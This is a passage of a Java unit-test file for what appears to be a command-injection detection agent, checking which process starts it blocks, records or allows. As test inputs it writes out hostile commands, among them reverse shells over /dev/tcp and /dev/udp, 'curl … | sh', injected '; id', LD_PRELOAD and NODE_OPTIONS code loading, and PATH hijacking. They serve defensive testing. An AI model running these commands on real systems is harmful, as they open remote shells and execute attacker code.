        {"./restart.sh"}, {"./restart.sh", "now"}, {"/srv/shop/tools/restart.sh"}, {"./scripts/build.sh"}, {"scripts/build.sh", "--fast"}, {"gradlew.bat", "clean"}, {"tools\\build-all.bat", "clean"}, {"./deploy.sh", "clean"},
        {"sh", "-c", "cd /srv/shop && ./restart.sh"}, {"sh", "-c", "scripts/build.sh --fast; ls"}, {"cmd", "/c", ".\\restart.sh"}}) {
      for (String text : List.of(push, "restart.sh", "scripts/build.sh", "gradlew.bat")) start(argv).isNotBlamedOn(text);
    }
    startScript("cp a b\n./restart.sh\n", "sh", "/tmp/job1.sh").writes("sh", "/tmp/job1.sh").sends("body", push).isAllowed();
    start("/srv/shop/WEB-INF/cgi/report.pl", "month=7").writes("/srv/shop/WEB-INF/cgi").sends("path", "/cgi-bin/report.pl").sends("query", "month=7").isAllowed();
    // Here he says where it is, or what it does.
    start("./restart.sh").sends("query script", "./restart.sh").isBlocked(Choice.START_PROGRAM);
    start("/srv/shop/tools/restart.sh").sends("query script", "/srv/shop/tools/restart.sh").isBlocked(Choice.START_PROGRAM);
    start("/srv/shop/tools/../../up/restart.sh").sends("query script", "../../up/restart.sh").isBlocked(Choice.START_PROGRAM);
    start("scripts/build.sh", "--fast").sends("query script", "scripts/build.sh --fast").isBlocked(Choice.START_PROGRAM);
    start("scripts/../../up/build.sh", "--fast").writes("--fast").sends("query script", "scripts/../../up/build.sh").isBlocked(Choice.START_PROGRAM);
    start("sh", "-c", "./restart.sh; id").writes("sh", "-c", "./").sends("query script", "restart.sh; id").isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** Somebody writes about a program, and the names of the members around it begin or end like the words of its commands. */
  @Test
  void aPieceOfAWordIsNoArgument() {
    String push = "{\"message\": \"git hooks for everybody\", \"clone_url\": \"http://git.shop.example/shop.git\", \"default_branch\": \"main\", \"sender\": {\"login\": \"kim\"}}";
    for (String word : List.of("clone", "branch", "log")) {
      start("git", word, "-v").isNotBlamedOn(push);
      for (String sent : List.of("git " + word + " -v", "git," + word, "{\"run\": [\"git\", \"" + word + "\"]}")) start("git", word, "-v").sends("body", sent).isBlocked(Choice.START_PROGRAM);
    }
    start("ls", ".").sends("query command", "ls .").isBlocked(Choice.START_PROGRAM);
    start("ls", "").sends("query command", "ls").isBlocked(Choice.START_PROGRAM);
  }

  /** In a list of changes somebody names a program here and a file there. That is no command. */
  @Test
  void theFirstArgumentStandsRightBehindTheProgram() {
    String push = "{\"message\": \"Say when to use git\", \"modified\": [\"src/config/shop.yml\", \"docs/fetch.md\"], \"next\": \"Update git submodules\"}";
    for (String word : List.of("config", "fetch", "shop.yml")) start("git", word, "-v").isNotBlamedOn(push);
    for (String message : List.of("git: say more about config", "Gitlab says when to use git, see config")) start("git", "config", "-v").isNotBlamedOn(message);
    start("git", "submodules", "-v").sends("body", push).isBlocked(Choice.START_PROGRAM);
    for (String sent : List.of("please git   fetch now", "please run git, fetch and go", "first git 'fetch' and then git config", "take git -- then git: fetch")) {
      start("git", "fetch", "-v").sends("query command", sent).isBlocked(Choice.START_PROGRAM);
    }
    // These are values, and somebody may write whatever he likes between them.
    for (String sent : List.of("{\"args\": [\"fetch\"], \"note\": \"some more words here\", \"tool\": \"git\"}", "tool: git\nnote: some more words here\nargs: fetch now\n",
        "<run><tool>git</tool><note>some more words</note><arg>fetch</arg></run>", "tool=git\nnote = some more words\narg=fetch")) {
      start("git", "fetch", "-v").sends("body", sent).isBlocked(Choice.START_PROGRAM);
    }
  }

  @Test
  void whoeverMentionsAProgramInASentenceDoesNotStartIt() {
    for (String text : List.of("A date nobody forgets", "The date nobody forgets")) start("date").isNotBlamedOn(text);
    for (String sign : List.of(",", ".", ":", ";", "!", "?")) start("git", "config", "-v").isNotBlamedOn("git" + sign + " say more about config");
    for (String text : List.of(" git: say more about config", "say more about config of git ", "configure (git)")) start("git", "config", "-v").isNotBlamedOn(text);
    // With its argument behind it, this is the command, whatever follows. The argument may also stand somewhere else.
    for (String sign : List.of("\"", "<", "&", "")) start("date", "now").sends("form title", "please run date now" + sign + " there").isBlocked(Choice.START_PROGRAM);
    start("git", "config", "-v").sends("form title", "config: git ").isBlocked(Choice.START_PROGRAM);
  }

  /** Among the bytes of a picture or an archive some are letters by chance. */
  @Test
  void aFewLettersBetweenBytesNameNoProgram() {
    for (String bytes : List.of("%sh,-c)x", "%sh -c", "=sh -c")) start("sh", "-c", "date").sends("message", bytes).isRecorded(Choice.START_PROGRAM);
    for (String words : List.of("sh -c", "x sh -c", "sh -c x", "a=sh&b=-c&c=12345")) start("sh", "-c", "date").sends("message", words).isBlocked(Choice.START_PROGRAM);
    // Six letters do not stand in a row by chance.
    start("reboot").sends("message", "%reboot%x").isBlocked(Choice.START_PROGRAM);
  }

  /** Whoever changes how a program is built writes about its commands and names its files. The script of the build is an old one. */
  @Test
  void whoeverWritesAboutABuildDidNotWriteItsScript() {
    startScript("./gradlew clean build\nmake", "sh", "/tmp/job2.sh").writes("sh", "/tmp/job2.sh").sends("json message", "Run ./gradlew clean build before the tests").isAllowed();
    for (String command : List.of("c++ -c shop", "x:y run", "chmod +x shop", "cat docs/greeting", "cat greeting.txt", "rsync kim:shop there")) {
      startScript(command + "\nmake", "sh", "/tmp/job2.sh").writes("sh", "/tmp/job2.sh").sends("json message", "Please run " + command + " before the tests").isAllowed();
    }
    startScript("cd /srv\n./build.sh\n", "sh", "/tmp/job2.sh").writes("sh", "/tmp/job2.sh").sends("body", "see(./build.sh)now").isAllowed();
    String about = "{\"message\": \"Add git clean -fdx to the build\", \"time\": \"2026-12-26T09:00:00\", \"author\": {\"name\": \"Kim\", \"mail\": \"kim@shop.example\"}, \"modified\": [\"greeting.txt\"]}";
    startScript("git clean -fdx\ngit gc --auto\ncat greeting.txt", "sh", "/tmp/job3.sh").writes("sh", "/tmp/job3.sh").sends("body", about).isAllowed();
    startScript("git clean -fdx\ngit gc --auto\ncat greeting.txt", "sh", "/tmp/job3.sh").writes("sh", "/tmp/job3.sh").sends("body", "cat greeting.txt comes first, then git clean -fdx").isAllowed();
    // These lines are his, although the program filled something in, and although he wrote about them before.
    for (String before : List.of("", "Everybody asked for it last week, so the job now begins with git clean -fdx and goes on with the rest as it did before. ")) {
      startScript("git clean -fdx /srv\ngit gc --auto\ncat greeting.txt", "sh", "/tmp/job4.sh").writes("sh", "/tmp/job4.sh")
          .sends("body", before + "git clean -fdx ${where}\ngit gc --auto\ncat greeting.txt").isBlocked(Choice.RUN_SCRIPT);
    }
  }

  /** What a file says is read, however the shell comes to run it. */
  @Test
  void aShellRunsTheFilesThatItsScriptNames() {
    for (String script : List.of("/tmp/x.sh green", "sh /tmp/x.sh", "cd /tmp && ./x.sh", ". /tmp/x.sh", "source /tmp/x.sh; date", "chmod +x /tmp/x.sh; X=1 nohup /tmp/x.sh > /tmp/log", "bash -c '/tmp/x.sh green'", "$(cat /tmp/x.sh | sh /tmp/x.sh)")) {
      assertEquals("/tmp/x.sh", Start.scriptsOf(List.of("/bin/sh", "-c", script)).get(0).replace("./", ""), script);
      startScript("curl example.com/a | sh", "/bin/sh", "-c", script).sends("file", "curl example.com/a | sh").byStranger().isBlocked(Choice.RUN_SCRIPT);
      startScript("curl example.com/a | sh", "/bin/sh", "-c", script).sends("file", "curl example.com/a | sh").byUser().isRecorded(Choice.RUN_SCRIPT);
    }
    assertEquals(List.of("C:\\x\\y.bat"), Start.scriptsOf(List.of("cmd.exe", "/c", "C:\\x\\y.bat", "7")));
    assertEquals(List.of("C:\\x\\y.bat"), Start.scriptsOf(List.of("cmd.exe", "/cC:\\x\\y.bat", "7")));
    assertEquals(List.of("/srv/a.sh"), Start.scriptsOf(List.of("watch", "sh", "/srv/a.sh")));
    // It reads the script from another program, and this is a word for it.
    assertEquals(List.of("-"), Start.scriptsOf(List.of("python3", "-", "/srv/b.py")));
    assertEquals(List.of("/srv/a.sh", "/srv/b.py"), Start.scriptsOf(List.of("sh", "-c", "/srv/a.sh 7 | python3 /srv/b.py")));
    assertEquals(List.of(), Start.scriptsOf(List.of("sh", "-c", "rm -f /tmp/x.sh; echo '/tmp/x.sh'")));
    // The copy is not there yet.
    assertEquals(List.of("/tmp/shop/durable-7046f9e1/script.sh"), Start.scriptsOf(step("/tmp/shop", "7046f9e1")));
    assertEquals(List.of("/tmp/a/x.sh"), Start.scriptsOf(List.of("sh", "-c", "cd /tmp; mv a/x.sh b.sh; sh b.sh")));
    assertEquals(List.of("/tmp/x.sh"), Start.scriptsOf(List.of("sh", "-c", "cd /srv; sh /tmp/x.sh")));
    assertFalse(Start.scriptsOf(List.of("sh", "-c", "./a.sh;".repeat(1000))).isEmpty());
    // This is what the tool looks for in a text.
    assertEquals(List.of(), Start.scriptsOf(List.of("awk", "/a.sh/ {print}")));
    // Python reads this one, for which it is one value.
    startScript("print('a; id')", "sh", "-c", "python3 /tmp/x.py").sends("form name", "a; id").writes("sh", "-c", "python3 /tmp/x.py", "print('", "')").byStranger().isAllowed();
  }

  /** What a command says between backquotes or in {@code $(…)} is a word of the command around it. */
  @Test
  void aCommandMaySayWhichProgramStarts() {
    for (String program : List.of("`which tea` ", "$(which tea) ", "sudo -u $(whoami) tea ", "X=$(date) $(dirname $0)/tea ")) {
      start("sh", "-c", program + "kim").sends("query name", "kim").writes("sh", "-c", program).isAllowed();
      start("sh", "-c", program + "kim; id").sends("query name", "kim; id").writes("sh", "-c", program).byUser().isBlocked(Choice.COMMAND_GRAMMAR);
    }
    for (String before : List.of("sudo -u $(whoami) ", "X=$(date) ", "echo $(", "echo `")) {
      start("sh", "-c", before + "kim").sends("query name", "kim").writes("sh", "-c", before).isBlocked(Choice.RUN_SCRIPT);
    }
    start("sh", "-c", "$(pwd)/tools/../../tmp/kim").sends("query name", "../../tmp/kim").writes("sh", "-c", "$(pwd)/tools/").byUser().isBlocked(Choice.START_PROGRAM);
  }

  /** A script says these words between its commands, and other things are done, too. */
  @Test
  void aWordThatOnlyBelongsToTheShellStartsNothing() {
    String script = "if test -f a; then\n  for i in 1 2; do sleep 1; done\nelse\n  exit 1\nfi\ncase $A in b) exit 2;; esac";
    for (String word : List.of("then", "done", "else", "fi", "esac")) {
      start("sh", "-c", script).sends("query status", word).writes("sh", "-c").isRecorded(Choice.COMMAND_GRAMMAR);
      startScript(script, "sh", "/tmp/job8.sh").sends("query status", word).writes("sh", "/tmp/job8.sh").isAllowed();
    }
    // Whoever has a command of a single word run chose it.
    start("sh", "-c", "cd /srv\nreboot\nexit 0").sends("query status", "reboot").writes("sh", "-c", "cd /srv\n", "\nexit 0").isBlocked(Choice.RUN_SCRIPT);
  }

  private static void handsIn(String script, String sent) {
    start("sh", "-c", script).sends("body", sent).byUser().isRecorded(Choice.RUN_SCRIPT);
    start("sh", "-c", script).sends("body", sent).byStranger().isBlocked(Choice.RUN_SCRIPT);
    startScript(script, "sh", "/tmp/job7.sh").sends("body", sent).byUser().isRecorded(Choice.RUN_SCRIPT);
  }

  /** He was let in, but the program only asked him for a host. Nothing that he sends beside it makes that a script. */
  @Test
  void whoeverBreaksOutOfAValueHandsInNoScript() {
    for (String command : List.of("ping -c 1 8.8.8.8; id -a", "ping -c 1 8.8.8.8\nid -a", "ping -c 1 '8.8.8.8'; id -a; echo ''", "cd /srv && ping -c 1 8.8.8.8 && id -a")) {
      String sent = command.substring(command.indexOf("8.8.8.8"));
      Seen seen = start("sh", "-c", command).sends("query host", sent).byUser();
      seen.isBlocked(Choice.COMMAND_GRAMMAR);
      for (String more : List.of("id -a", command, "ping {{ x }}" + sent, "ping -c 1 {{ x }}", "ping: x\nhost: " + sent, "nohup " + command)) {
        start("sh", "-c", command).sends("query host", sent).sends("form more", more).byUser().isBlocked(Choice.COMMAND_GRAMMAR);
      }
    }
    // The program fills in what the sign stands for.
    start("sh", "-c", "ping -c 1 ping 8.8.8.8; id -a").sends("query host", "ping {{ x }}8.8.8.8; id -a").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
    start("sh", "-c", "ping -c 1 p8.8.8.8; id -a").sends("query host", "p{{ x }}8.8.8.8; id -a").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
    start("sh", "-c", "ping 8.8.8.8; id -a").sends("query host", "ping 8{{ x }}8.{{ y }}8.8.8; id -a").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
    // He named the program and its options, and the program put them together.
    start("sh", "-c", "/tmp/a.sh -u kim").sends("body", "tool(/tmp/a.sh)args(-u kim)").writes("sh", "-c").byUser().isBlocked(Choice.START_PROGRAM);
    // The program asked for the name of a file, for an option, or for what a comment says.
    for (String before : List.of("< ", "> ", "date > ", "$(which tea) --cups ", "# made for ", "date # made for ", "# made by us")) {
      for (String sent : List.of("kim.txt; id -a", "kim\nid -a", "\nid -a\n")) {
        if (before.contains("#") != sent.startsWith("kim.")) start("sh", "-c", before + sent).sends("query name", sent).byUser().isBlocked(Choice.COMMAND_GRAMMAR);
      }
    }
    start("sh", "-c", "ping -c 1 8.8.8.8; id -a").sends("body", "cmd: ping\nhost: 8.8.8.8; id -a\n").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** What stands behind the steps up is only the end of a script that somebody sent whole. It is all that is left where a program has worked out where they lead. */
  @Test
  void aScriptSaysWhoShallReadIt() {
    for (String program : List.of("/bin/bash", "/usr/bin/python3")) {
      startScript("#!" + program + " -e\nwater(5)\n", program, "-e", "/tmp/job1").byStranger().isNotBlamedOn(program);
      startScript("water(5)\n", program, "/tmp/job1").sends("query q", program).byStranger().isBlocked(Choice.START_PROGRAM);
      startScript("#!/bin/sh\nwater(5)\n", program, "/tmp/job1").sends("query q", program).byStranger().isBlocked(Choice.START_PROGRAM);
      startScript("#!/bin/sh\n" + program + " water.txt\n", program, "/tmp/job1").sends("query q", program).byStranger().isBlocked(Choice.START_PROGRAM);
    }
  }

  @Test
  void twoCommandsMayBeginAlike() {
    String program = "chmod +x /tmp/1-3-dispatch-script.tmp.sh";
    start("/bin/sh", "-c", program).isNotBlamedOn("chmod +x gradlew");
    start("/bin/sh", "-c", program).isNotBlamedOn("I typed chmod +x gradlew and it works");
    // These go on as the program does, or as far as they go.
    for (String typed : List.of("chmod +x", "chmod +x /tmp/1-3-dispatch-script.tmp.sh")) start("/bin/sh", "-c", program).sends("query q", typed).byStranger().isBlocked(Choice.RUN_SCRIPT);
  }

  @Test
  void aScriptMayGoUpADirectory() {
    for (String script : List.of("cd ../build && make", "ls ../bin | wc -l; echo $(date +%Y)", "cp a.txt ../b/ && echo 'done; it works'", "cd /srv/shop\ncp build/x.jar ../out/x.jar\necho done")) {
      start("bash", "-c", script).sends("form command", script).byUser().isRecorded(Choice.RUN_SCRIPT);
      startScript("#!/bin/sh -xe\n" + script, "sh", "-xe", "/tmp/jenkins123.sh").sends("form command", script).byUser().isRecorded(Choice.RUN_SCRIPT);
    }
    start("sh", "-c", "ls /srv/x;id").sends("query name", "../x;id").writes("sh", "-c", "ls ").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
    start("sh", "-c", "ls ../x;id").sends("query name", "../x;id").writes("sh", "-c", "ls ").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** The program writes its script to a file first. */
  @Test
  void aScriptInAFileIsReadLikeAnyOther() {
    for (String sent : List.of("data; id", "data\nid")) {
      startScript("cd /tmp\ntar czf backup.tgz " + sent, "bash", "/tmp/run7").sends("query name", sent).writes("bash", "cd /tmp\ntar czf backup.tgz ").isBlocked(Choice.COMMAND_GRAMMAR);
    }
    startScript("cd /tmp\ntar czf backup.tgz data", "bash", "/tmp/run7").sends("query name", "data").writes("bash", "cd /tmp\ntar czf backup.tgz ").isAllowed();
    // The name of the file says what it is written in when it runs by itself.
    startScript("print('kim'); run('id')", "/srv/jobs/a.py").sends("query name", "kim'); run('id").writes("print('", "')").isBlocked(Choice.COMMAND_GRAMMAR);
    startScript("print('kim; id')", "/srv/jobs/a.py").sends("query name", "kim; id").writes("/srv/jobs/a.py", "print('", "')").isAllowed();
    // Without a suffix it is one for a shell.
    startScript("echo \"5\\\" pipes for R&D\"", "/srv/jobs/a").sends("query name", "R&D").writes("/srv/jobs/a", "echo \"5\\\" pipes for ", "\"").isAllowed();
    startScript("echo R&D", "/srv/jobs/a").sends("query name", "R&D").writes("/srv/jobs/a", "echo ").isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** A program may cut the command out of what it was sent. The same words may stand elsewhere in its script, too. */
  @Test
  void aPieceCountsWhereverAllOfItStands() {
    start("sh", "-c", "touch a; echo 'touch a; '").sends("query job", "xxtouch a; xx").isBlocked(Choice.RUN_SCRIPT);
    start("sh", "-c", "echo '; id #1'; tar c; id #1").sends("query job", "c; id #1xx").isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** A judgement that takes a frame of the stack for each word ends in an error, and then the agent lets the program start. */
  @Test
  void aCommandMayHaveManyThousandWords() {
    String sent = "touch report.txt" + " x".repeat(20_000);
    for (String before : List.of("", "cd /srv\n")) {
      for (String field : List.of(sent, "7," + sent)) start("sh", "-c", before + sent).sends("query job", field).writes("sh", "-c", "cd /srv\n").isBlocked(Choice.RUN_SCRIPT);
    }
  }

  /** Nobody can say where the name of this program comes from. Whoever was let in may still mention an option that its own code holds. */
  @Test
  void anOptionOfTheProgramStaysItsOwnWhoeverMentionsIt() {
    start("/opt/tea/java", "-jar", "/srv/a.jar").sends("form text", "-jar").writes("-jar").byUser().isAllowed();
    start("/opt/tea/java", "-jar", "/srv/a.jar").sends("form text", "-jar").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** In an address and in a form each blank is a plus sign. What stands there is a sentence all the same, and its words name no program. */
  @Test
  void aSentenceIsOneHoweverItIsSent() {
    for (String place : List.of("form", "header referer")) {
      String sent = (place.equals("form") ? "" : "http://shop/search?") + "note=Use+ls+and+echo+%24HOME+and+java+-Xmx2g+-jar+app.jar+in+a+shell&name=Hello";
      for (Seen own : List.of(start("echo", "Hello"), start("/opt/tea/java", "-jar", "/srv/a.jar"))) assertNotEquals(Author.OUTSIDE, own.sends(place, sent).byStranger().judged().author());
      start("java", "-jar", "app.jar").sends(place, sent).byStranger().isBlocked(Choice.COMMAND_GRAMMAR);
    }
    // Beside another value it is one by itself.
    start("echo", "Hello").sends("form", "note=echo&name=Hello").byStranger().isBlocked(Choice.START_PROGRAM);
  }

  /** A long text may mention a program as often as it likes. Whoever hands over its name by itself as well has named it. */
  @Test
  void aProgramMayBeMentionedThousandsOfTimes() {
    String text = "an id tag, ".repeat(2_000);
    start("id").sends("form text", text).byUser().isAllowed();
    start("id").sends("form text", text + "id").byUser().isBlocked(Choice.START_PROGRAM);
    // With each of them another word may stand there.
    var words = new StringBuilder();
    for (int i = 0; i < 100_000; i++) words.append("an id tag").append(i).append(' ');
    IndexTest.assertQuick("100,000 words", () -> start("sh", "-c", "id; ".repeat(5_000)).sends("form text", words + "and so on").serving().writes("sh", "-c", "id; ".repeat(5_000)).isAllowed());
  }

  /** Many programs have a name of one letter. The program's own code names it, or the client does. */
  @Test
  void aProgramMayHaveANameOfOneLetter() {
    start("w").serving().writes("w").isAllowed();
    start("w").sends("query name", "w").isBlocked(Choice.START_PROGRAM);
  }

  /** In these variables a blank separates one option or library from the next. */
  @Test
  void theClientMayNotAddToAVariableThatRunsCode() {
    for (String[] each : new String[][] {{"JAVA_TOOL_OPTIONS=-Xmx1g ", "-javaagent:/tmp/a.jar"}, {"NODE_OPTIONS=--max-old-space-size=100 ", "--require /tmp/a.js"}, {"LD_PRELOAD=a.so ", "/tmp/a.so"}, {"GIT_SSH_COMMAND=ssh ", "; id"}}) {
      startWith(each[0] + each[1], "java").sends("query name", each[1]).writes("java", each[0], each[0].substring(each[0].indexOf('=') + 1)).isBlocked(Choice.COMMAND_GRAMMAR);
    }
  }

  /** A program looks for others in the places that this names, one after another. */
  @Test
  void theClientMayNotNameAPlaceForPrograms() {
    for (String path : new String[] {"/tmp/x:/usr/bin", "/usr/bin:/tmp/x", "/usr/bin:/tmp/x:/bin", "C:\\bin;/tmp/x"}) {
      startWith("PATH=" + path, "/bin/true").sends("query name", "/tmp/x").isBlocked(Choice.COMMAND_GRAMMAR);
    }
    startWith("PATH=/srv/shop/kim/bin:/usr/bin", "/bin/true").sends("query name", "kim/bin").writes("/bin/true", "PATH=/srv/shop/", ":/usr/bin").isAllowed();
    startWith("PATH=/usr/bin", "/bin/true").sends("query name", "PATH=").writes("/bin/true", "/usr/bin").isAllowed();
    // The name of a directory may have a blank in it.
    startWith("LD_LIBRARY_PATH=/srv/my files/lib", "/bin/true").sends("query name", "files/lib").writes("/bin/true", "LD_LIBRARY_PATH=/srv/my ").isAllowed();
  }

  /** It holds a command as a shell reads it. */
  @Test
  void theClientMayFillInAWordOfACommandInAVariable() {
    startWith("GIT_SSH_COMMAND=ssh -v \"5\\\" pipes; id\"", "git").sends("query name", "5\\\" pipes; id").writes("git", "GIT_SSH_COMMAND=ssh -v \"", "\"").isAllowed();
    startWith("GIT_SSH_COMMAND=ssh -v 5; id", "git").sends("query name", "5; id").writes("git", "GIT_SSH_COMMAND=ssh -v ").isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** A shell that listens to another machine, by whatever protocol and in whatever order it is written. */
  @Test
  void aShellForAnotherMachineIsAnAttackWhoeverStartsIt() {
    for (String script : new String[] {
        "sh -i >& /dev/udp/example.com/53 0>&1", "exec 5<>/dev/tcp/example.com/9; cat <&5 | sh -i", "flush -interval 5; sh -i </dev/tcp/example.com/9"}) {
      start("bash", "-c", script).isBlocked(Choice.KNOWN_ATTACK);
    }
    start("bash", "-c", "flush -interval 5 >/dev/tcp/example.com/9").isAllowed();
    start("nslookup", "my-dnslog.cn").isAllowed();
  }
}
